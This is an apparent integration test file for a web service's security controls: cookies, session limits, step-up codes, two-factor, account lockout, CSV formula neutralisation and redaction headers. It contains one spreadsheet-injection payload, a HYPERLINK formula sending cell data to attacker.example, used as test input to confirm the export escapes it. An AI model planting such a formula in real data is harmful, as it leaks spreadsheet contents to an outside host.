"""Against real Postgres and Redis: cookie names,
session limits, step-up, two-factor for every role, the per-account sign-in
limit, and CSV cells a spreadsheet cannot run."""

from __future__ import annotations

import csv
import io
import json
import uuid
import zipfile
from collections.abc import Awaitable, Callable
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import httpx
import pytest
from sqlalchemy import select, text, update

from app.core import signing
from app.core.config import get_settings
from app.db import grants
from app.db.models import AccountLock, AuditEvent, Incident, Member, MemberSession, Role
from app.db.redis import Purpose
from app.db.redis import client as redis_client
from app.db.session import session_scope
from app.modules.audit import chain as audit_chain
from app.modules.identity.lockout import INCIDENT_TITLE
from tests.integration.conftest import (
    PASSWORD,
    add_member,
    as_role,
    code,
    drain,
    enrol,
    key,
    mint,
    owner,
    policy,
    requires_db,
    sign_in,
)
from tests.integration.test_operations import verifier
from tests.integration.test_privacy import data_request
from tests.integration.test_refusals_and_savings import ask, live_app, live_key

pytestmark = [requires_db, pytest.mark.asyncio]

ROOT = Path(__file__).resolve().parents[2]
Browser = Callable[..., httpx.AsyncClient]


async def _member_id(username: str) -> uuid.UUID:
    async with session_scope() as db:
        found = await db.execute(select(Member.id).where(Member.username == username))
        return found.scalar_one()


async def stale(username: str) -> None:
    """Every session of this member last saw a code eleven minutes ago."""
    member = await _member_id(username)
    async with session_scope() as db:
        await db.execute(
            update(MemberSession)
            .where(MemberSession.member_id == member)
            .values(stepped_up_at=datetime.now(UTC) - timedelta(minutes=11))
        )


async def step_up(http: httpx.AsyncClient, username: str, secret: str) -> httpx.Response:
    """Forgets the last code used, as `sign_in` does, and the per-address step-up
    throttle, which a test confirming ten actions in a second would trip."""
    async with session_scope() as db:
        await db.execute(
            update(Member).where(Member.username == username).values(totp_last_step=None)
        )
    redis = redis_client(Purpose.RATELIMIT)
    async for counter in redis.scan_iter(match="auth:step-up:*"):
        await redis.delete(counter)
    return await http.post("/api/v1/auth/step-up", json={"code": code(secret)})


def set_cookies(response: httpx.Response) -> dict[str, str]:
    return {h.split("=", 1)[0]: h for h in response.headers.get_list("set-cookie")}


# --------------------------------------------------------------------------
# session and CSRF cookies, A2
# --------------------------------------------------------------------------


async def test_development_keeps_the_plain_cookie_names(
    client: httpx.AsyncClient, clean_db: None
) -> None:
    created = await client.post(
        "/api/v1/auth/signup",
        json={"organization_name": "Plain", "username": "plain-owner", "password": PASSWORD},
    )
    cookies = set_cookies(created)
    assert set(cookies) >= {"sentrara_session", "sentrara_csrf"}
    assert "HttpOnly" in cookies["sentrara_session"]
    assert "Secure" not in cookies["sentrara_session"]


async def test_production_names_cookies_host_only(
    app: Any, clean_db: None, monkeypatch: pytest.MonkeyPatch
) -> None:
    """`__Host-`: Secure, Path=/ and no Domain, so a sibling hostname such as Demo
    Lender's cannot set or overwrite them. Sent by hand: a client does not
    send a Secure cookie over plain http."""
    monkeypatch.setattr(get_settings(), "env", "production")
    token = "t" * 43
    async with httpx.AsyncClient(
        transport=httpx.ASGITransport(app=as_role(app, grants.GATEWAY)),
        base_url="http://sentrara",
    ) as http:
        first = await http.get("/api/v1/auth/me")
        assert "__Host-sentrara_csrf" in set_cookies(first)
        created = await http.post(
            "/api/v1/auth/signup",
            headers={"cookie": f"__Host-sentrara_csrf={token}", "x-csrf-token": token},
            json={"organization_name": "Hosted", "username": "host-owner", "password": PASSWORD},
        )
        # The plain name is not read in production, so it is no CSRF token there.
        plain = await http.post(
            "/api/v1/auth/logout",
            headers={"cookie": f"sentrara_csrf={token}", "x-csrf-token": token},
        )
        assert plain.status_code == 403
    assert created.status_code == 201, created.text
    cookies = set_cookies(created)
    assert set(cookies) >= {"__Host-sentrara_session", "__Host-sentrara_csrf"}
    for name in ("__Host-sentrara_session", "__Host-sentrara_csrf"):
        attributes = [a.strip().lower() for a in cookies[name].split(";")]
        assert "secure" in attributes
        assert "path=/" in attributes
        assert not any(a.startswith("domain") for a in attributes)
    assert "httponly" in cookies["__Host-sentrara_session"].lower()
    assert "sentrara_session" not in cookies


# --------------------------------------------------------------------------
# session limits, A4
# --------------------------------------------------------------------------


async def _age(username: str, *, idle: timedelta | None = None, past_end: bool = False) -> None:
    member = await _member_id(username)
    values: dict[str, Any] = {}
    if idle is not None:
        values["last_seen_at"] = datetime.now(UTC) - idle
    if past_end:
        values["expires_at"] = datetime.now(UTC) - timedelta(seconds=1)
    async with session_scope() as db:
        await db.execute(
            update(MemberSession).where(MemberSession.member_id == member).values(**values)
        )


async def test_an_owner_is_signed_out_after_thirty_idle_minutes(
    client: httpx.AsyncClient, clean_db: None
) -> None:
    await owner(client)
    await _age("owner-a", idle=timedelta(minutes=29))
    assert (await client.get("/api/v1/auth/me")).status_code == 200
    await _age("owner-a", idle=timedelta(minutes=31))
    ended = await client.get("/api/v1/auth/me")
    assert ended.status_code == 401
    assert "without use" in ended.json()["error"]["message"]
    # Revoked for good, and written down.
    assert (await client.get("/api/v1/auth/me")).status_code == 401
    async with session_scope() as db:
        event = (
            await db.execute(select(AuditEvent).where(AuditEvent.action == "session.expired"))
        ).scalar_one()
    assert event.after == {"reason": "idle"}


async def test_other_roles_get_eight_idle_hours_and_everyone_seven_days(
    client: httpx.AsyncClient, clean_db: None, new_browser: Browser
) -> None:
    me = await owner(client)
    secret = await add_member(me["organization"]["id"], Role.DEVELOPER, "dev-1")
    dev = new_browser()
    assert (await sign_in(dev, "dev-1", secret)).status_code == 200
    await _age("dev-1", idle=timedelta(hours=7, minutes=50))
    assert (await dev.get("/api/v1/auth/me")).status_code == 200
    await _age("dev-1", idle=timedelta(hours=8, minutes=1))
    assert (await dev.get("/api/v1/auth/me")).status_code == 401

    assert (await sign_in(dev, "dev-1", secret)).status_code == 200
    async with session_scope() as db:
        row = (
            await db.execute(
                select(MemberSession).where(
                    MemberSession.member_id == await _member_id("dev-1"),
                    MemberSession.revoked_at.is_(None),
                )
            )
        ).scalar_one()
    assert timedelta(days=6, hours=23) < row.expires_at - row.created_at <= timedelta(days=7)
    await _age("dev-1", past_end=True)
    assert (await dev.get("/api/v1/auth/me")).status_code == 401


# --------------------------------------------------------------------------
# step-up: A4
# --------------------------------------------------------------------------


Action = Callable[[], Awaitable[httpx.Response]]


async def _confirm(
    http: httpx.AsyncClient, username: str, secret: str, action: Action, *, wrong: bool = False
) -> None:
    await stale(username)
    refused = await action()
    assert refused.status_code == 403, refused.text
    assert refused.json()["error"]["code"] == "STEP_UP_REQUIRED"
    if wrong:
        guessed = await http.post("/api/v1/auth/step-up", json={"code": "000000"})
        assert guessed.status_code == 400
        assert (await action()).status_code == 403
    assert (await step_up(http, username, secret)).status_code == 204
    done = await action()
    assert done.status_code < 300, done.text


async def test_each_sensitive_action_needs_a_code_from_the_last_ten_minutes(
    client: httpx.AsyncClient, clean_db: None, provider_accepts: None, new_browser: Browser
) -> None:
    me = await owner(client)
    org = me["organization"]["id"]
    secret = me["secret"]
    app_id = await live_app(client)
    live = await mint(client, app_id, name="first", mode="live")
    for username in ("role-x", "remove-x", "totp-x", "reset-x"):
        await add_member(org, Role.DEVELOPER, username)
    members = {m["username"]: m["id"] for m in (await client.get("/api/v1/members")).json()}
    span = {
        "since": (datetime.now(UTC) - timedelta(days=1)).isoformat(),
        "until": (datetime.now(UTC) + timedelta(minutes=1)).isoformat(),
    }
    actions: dict[str, Action] = {
        "mint a live key": lambda: client.post(
            f"/api/v1/applications/{app_id}/keys", json={"name": "k2", "mode": "live"}
        ),
        "rotate a live key": lambda: client.post(
            f"/api/v1/applications/{app_id}/keys/{live['key']['id']}/rotate"
        ),
        "set a provider key": lambda: client.put(
            f"/api/v1/applications/{app_id}/provider",
            json={"provider": "groq", "api_key": key()},
        ),
        "change a role": lambda: client.patch(
            f"/api/v1/members/{members['role-x']}", json={"role": "viewer"}
        ),
        "remove a member": lambda: client.delete(f"/api/v1/members/{members['remove-x']}"),
        "reset two-factor": lambda: client.post(
            f"/api/v1/members/{members['totp-x']}/two-factor/reset"
        ),
        "issue a reset link": lambda: client.post(
            f"/api/v1/members/{members['reset-x']}/password-reset"
        ),
        "export": lambda: client.post(
            "/api/v1/exports", json={"kind": "audit", "format": "json", **span}
        ),
        "evidence pack": lambda: client.post("/api/v1/exports", json={"kind": "evidence", **span}),
        "retention": lambda: client.patch("/api/v1/privacy/settings", json={"retention_days": 200}),
    }
    for n, (name, action) in enumerate(actions.items()):
        try:
            await _confirm(client, "owner-a", secret, action, wrong=n == 0)
        except AssertionError as exc:
            raise AssertionError(f"{name}: {exc}") from exc

    # A test key spends nothing, so it needs no code.
    await stale("owner-a")
    test_key = await client.post(
        f"/api/v1/applications/{app_id}/keys", json={"name": "t", "mode": "test"}
    )
    assert test_key.status_code == 201

    # Both sides written down.
    async with session_scope() as db:
        actions_seen = [
            a
            for (a,) in (
                await db.execute(
                    select(AuditEvent.action).where(
                        AuditEvent.action.in_(["member.step_up", "member.step_up_failed"])
                    )
                )
            ).all()
        ]
    assert actions_seen.count("member.step_up") == len(actions)
    assert actions_seen.count("member.step_up_failed") == 1


async def test_approving_an_erasure_needs_a_fresh_code(
    client: httpx.AsyncClient, clean_db: None, mock_provider: None, new_browser: Browser
) -> None:
    me = await owner(client)
    org = me["organization"]["id"]
    app_id = await live_app(client)
    api_key = await live_key(client, app_id)
    assert (await ask(client, api_key, customer="leaving")).status_code == 200
    await drain()
    request_id = await data_request(api_key, client, "leaving", "erasure")
    secret = await add_member(org, Role.PRIVACY_OFFICER, "priv-1")
    assert secret
    officer = new_browser()
    assert (await sign_in(officer, "priv-1", secret)).status_code == 200
    await _confirm(
        officer,
        "priv-1",
        secret,
        lambda: officer.post(
            f"/api/v1/privacy/requests/{request_id}/approve", json={"reason": "identity_verified"}
        ),
    )


# --------------------------------------------------------------------------
# two-factor for every role: A5
# --------------------------------------------------------------------------


@pytest.mark.parametrize(
    "role", [Role.DEVELOPER, Role.SECURITY_ANALYST, Role.SUPPORT_AGENT, Role.VIEWER]
)
async def test_every_role_enrols_before_anything_else(
    client: httpx.AsyncClient, clean_db: None, new_browser: Browser, role: Role
) -> None:
    await owner(client)
    invited = await client.post("/api/v1/invites", json={"role": role.value})
    assert invited.status_code == 201, invited.text
    person = new_browser()
    await person.get("/api/v1/auth/me")
    joined = await person.post(
        "/api/v1/auth/invites/accept",
        json={"token": invited.json()["token"], "username": "new-1", "password": PASSWORD},
    )
    assert joined.status_code == 201
    assert joined.json()["totp_required"] is True
    blocked = await person.get("/api/v1/applications")
    assert blocked.status_code == 403
    assert blocked.json()["error"]["code"] == "TOTP_ENROLMENT_REQUIRED"
    await enrol(person)
    assert (await person.get("/api/v1/auth/me")).json()["totp_required"] is False


# --------------------------------------------------------------------------
# the per-account sign-in limit: A6
# --------------------------------------------------------------------------


async def _fail(browser: Browser, ip: str, username: str = "owner-a") -> httpx.Response:
    http = browser(ip)
    await http.get("/api/v1/auth/me")
    return await http.post(
        "/api/v1/auth/login", json={"username": username, "password": "wrong password here"}
    )


async def test_failures_from_many_addresses_lock_the_account_and_say_nothing_more(
    client: httpx.AsyncClient, clean_db: None, new_browser: Browser
) -> None:
    me = await owner(client)
    unknown = await _fail(new_browser, "198.51.100.200", username="nobody-here")
    for i in range(10):
        answer = await _fail(new_browser, f"198.51.100.{i}")
        assert answer.status_code == 401
    # From an address never seen before, with the right password and code.
    fresh = new_browser("198.51.100.99")
    locked = await sign_in(fresh, "owner-a", me["secret"])
    assert locked.status_code == 401
    assert locked.json()["error"] == {**unknown.json()["error"], "request_id": ANY}
    async with session_scope() as db:
        row = await db.get(AccountLock, await _member_id("owner-a"))
    assert row is not None
    assert row.level == 1
    assert row.locked_until is not None
    assert timedelta(minutes=14) < row.locked_until - datetime.now(UTC) <= timedelta(minutes=15)

    # A repeat doubles it.
    async with session_scope() as db:
        await db.execute(
            update(AccountLock).values(locked_until=datetime.now(UTC) - timedelta(seconds=1))
        )
    for i in range(10):
        await _fail(new_browser, f"198.51.100.{20 + i}")
    async with session_scope() as db:
        row = await db.get(AccountLock, await _member_id("owner-a"))
    assert row is not None
    assert row.level == 2
    assert row.locked_until is not None
    assert timedelta(minutes=29) < row.locked_until - datetime.now(UTC) <= timedelta(minutes=30)


async def test_the_lock_doubles_to_at_most_four_hours(
    client: httpx.AsyncClient, clean_db: None, new_browser: Browser
) -> None:
    await owner(client)
    member = await _member_id("owner-a")
    async with session_scope() as db:
        db.add(
            AccountLock(
                member_id=member,
                organization_id=(await db.get(Member, member)).organization_id,  # type: ignore[union-attr]
                level=6,
                last_locked_at=datetime.now(UTC) - timedelta(hours=1),
                failures=9,
            )
        )
    await _fail(new_browser, "198.51.100.77")
    async with session_scope() as db:
        row = await db.get(AccountLock, member)
    assert row is not None
    assert row.locked_until is not None
    assert (
        timedelta(hours=3, minutes=59) < row.locked_until - datetime.now(UTC) <= timedelta(hours=4)
    )


async def test_twenty_failures_in_an_hour_open_a_security_incident(
    client: httpx.AsyncClient, clean_db: None, new_browser: Browser
) -> None:
    me = await owner(client)
    for i in range(21):
        await _fail(new_browser, f"192.0.2.{i}")
    async with session_scope() as db:
        incidents = (
            (
                await db.execute(
                    select(Incident).where(
                        Incident.organization_id == uuid.UUID(me["organization"]["id"])
                    )
                )
            )
            .scalars()
            .all()
        )
    assert [(i.kind, i.title) for i in incidents] == [("security", INCIDENT_TITLE)]
    # Once an hour at most.
    for i in range(5):
        await _fail(new_browser, f"192.0.2.{100 + i}")
    async with session_scope() as db:
        count = (await db.execute(text("SELECT count(*) FROM operations.incidents"))).scalar_one()
    assert count == 1


async def test_the_per_address_limit_still_holds(
    fresh_minute: None, client: httpx.AsyncClient, clean_db: None, new_browser: Browser
) -> None:
    await owner(client)
    http = new_browser("203.0.113.50")
    await http.get("/api/v1/auth/me")
    codes = [
        (
            await http.post(
                "/api/v1/auth/login", json={"username": "someone", "password": "not it at all"}
            )
        ).status_code
        for _ in range(11)
    ]
    assert codes[-1] == 429


class _Any:
    def __eq__(self, other: object) -> bool:
        return True

    def __hash__(self) -> int:
        return 0


ANY = _Any()


# --------------------------------------------------------------------------
# CSV cells a spreadsheet cannot run (A7)
# --------------------------------------------------------------------------

FORMULA = '=HYPERLINK("http://attacker.example/?d="&A1,"Click")'


async def test_a_formula_customer_id_is_neutralised_and_the_export_still_verifies(
    client: httpx.AsyncClient,
    clean_db: None,
    mock_provider: None,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    if not get_settings().checkpoint_key:
        monkeypatch.setattr(get_settings(), "checkpoint_key", "cd" * 32)
    await owner(client)
    app_id = await live_app(client)
    api_key = await live_key(client, app_id)
    for who in (FORMULA, "+1-800", "@sum(A1)", "plain-customer"):
        assert (await ask(client, api_key, customer=who)).status_code == 200
    await drain()
    await audit_chain.chain_all()
    span = {
        "since": (datetime.now(UTC) - timedelta(days=1)).isoformat(),
        "until": (datetime.now(UTC) + timedelta(minutes=1)).isoformat(),
    }
    exported = await client.post("/api/v1/exports", json={"kind": "calls", "format": "csv", **span})
    assert exported.status_code == 200, exported.text
    path = tmp_path / "calls.zip"
    path.write_bytes(exported.content)
    with zipfile.ZipFile(path) as archive:
        rows = list(csv.DictReader(io.StringIO(archive.read("call-records.csv").decode())))
    ids = {r["customer_id"] for r in rows}
    assert ids == {"'" + FORMULA, "'+1-800", "'@sum(A1)", "plain-customer"}
    # No cell anywhere starts with a character a spreadsheet would run.
    for row in rows:
        for value in row.values():
            assert value[:1] not in {"=", "+", "-", "@", "\t", "\r"}, value

    public = signing.public_key_hex(get_settings().checkpoint_key) or ""
    result = verifier(path, public)
    assert result.returncode == 0, result.stdout
    assert "were written with an apostrophe in front" in result.stdout

    # The JSON export carries the value as it is: nothing there is a spreadsheet.
    as_json = await client.post("/api/v1/exports", json={"kind": "calls", "format": "json", **span})
    customers = {r["extra"]["customer_id"] for r in json.loads(as_json.content)["rows"]}
    assert FORMULA in customers


# --------------------------------------------------------------------------
# the redaction notice header: B4
# --------------------------------------------------------------------------


async def test_the_app_is_told_which_kinds_were_removed_and_nothing_else(
    client: httpx.AsyncClient, clean_db: None, mock_provider: None
) -> None:
    await owner(client)
    app_id = await live_app(client)
    api_key = await live_key(client, app_id)
    await policy(
        client,
        app_id,
        [
            {
                "id": "redact-ids",
                "action": "redact",
                "when": {"type": "signal", "signal": "pii.pan", "where": "prompt"},
                "customer_message": "We removed your PAN before sending.",
            },
            {
                "id": "redact-aadhaar",
                "action": "redact",
                "when": {"type": "signal", "signal": "pii.aadhaar", "where": "prompt"},
                "customer_message": "We removed your Aadhaar before sending.",
            },
        ],
    )
    said = "My PAN is ABCPE1234F and my Aadhaar is 2345 6789 0124, when is my EMI?"
    answered = await ask(client, api_key, [{"role": "user", "content": said}])
    assert answered.status_code == 200, answered.text
    assert answered.headers["x-sentrara-redacted-types"] == "aadhaar,pan"
    assert int(answered.headers["x-sentrara-redactions"]) == 2
    plain = await ask(client, api_key, [{"role": "user", "content": "When is my EMI?"}])
    assert "x-sentrara-redacted-types" not in plain.headers
